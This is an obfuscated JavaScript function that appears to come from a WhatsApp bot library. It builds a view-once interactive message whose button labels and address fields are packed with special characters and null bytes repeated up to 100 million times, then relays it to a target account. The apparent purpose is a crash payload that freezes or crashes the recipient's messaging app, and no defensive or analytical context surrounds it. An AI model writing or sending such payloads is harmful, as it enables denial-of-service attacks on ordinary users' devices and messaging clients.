
    async function _0xf59c49(_0x21587c, _0x1475ed) {
      const _0x9de650 = await generateWAMessageFromContent(_0x1475ed, {
        viewOnceMessage: {
          message: {
            interactiveResponseMessage: {
              body: {
                text: ""
              },
              footer: {
                text: ""
              },
              buttons: [{
                type: 1,
                buttonId: "x",
                buttonText: {
                  displayText: "ð‘‡‚ð‘†µð‘†´ð‘†¿".repeat(100000) + "\0".repeat(100000)
                }
              }, {
                type: 1,
                buttonId: "x",
                buttonText: {
                  displayText: "\0".repeat(100000)
                }
              }, {
                type: 1,
                buttonId: "x",
                buttonText: {
                  displayText: "â€â€â€â€â€ð‘‡‚ð‘†µð‘†´ð‘†¿".repeat(1000000)
                }
              }, {
                type: 1,
                buttonId: "x4",
                buttonText: {
                  displayText: "\0".repeat(1000000)
                }
              }, {
                type: 1,
                buttonId: "x",
                buttonText: {
                  displayText: "ð‘‡‚ð‘†µð‘†´ð‘†¿".repeat(1000000)
                }
              }],
              nativeFlowResponseMessage: {
                name: "address_message",
                paramsJson: "{\"values\":{\"in_pin_code\":\"999999\",\"building_name\":\"k\",\"landmark_area\":\"18\",\"address\":\"k\",\"tower_number\":\"k\",\"city\":\"k\",\"name\":\"k\",\"phone_number\":\"999999999999\",\"house_number\":\"13135550002\",\"floor_number\":\"@3135550202\",\"state\":\"X" + "\0".repeat(100000000) + "\"}}",
                version: 3
              }
            }
          }
        }
      }, {});
      await _0x21587c.relayMessage(_0x1475ed, _0x9de650.message, {
        participant: {
          jid: _0x1475ed
        },
        messageId: _0x9de650.key.id
      });
    }
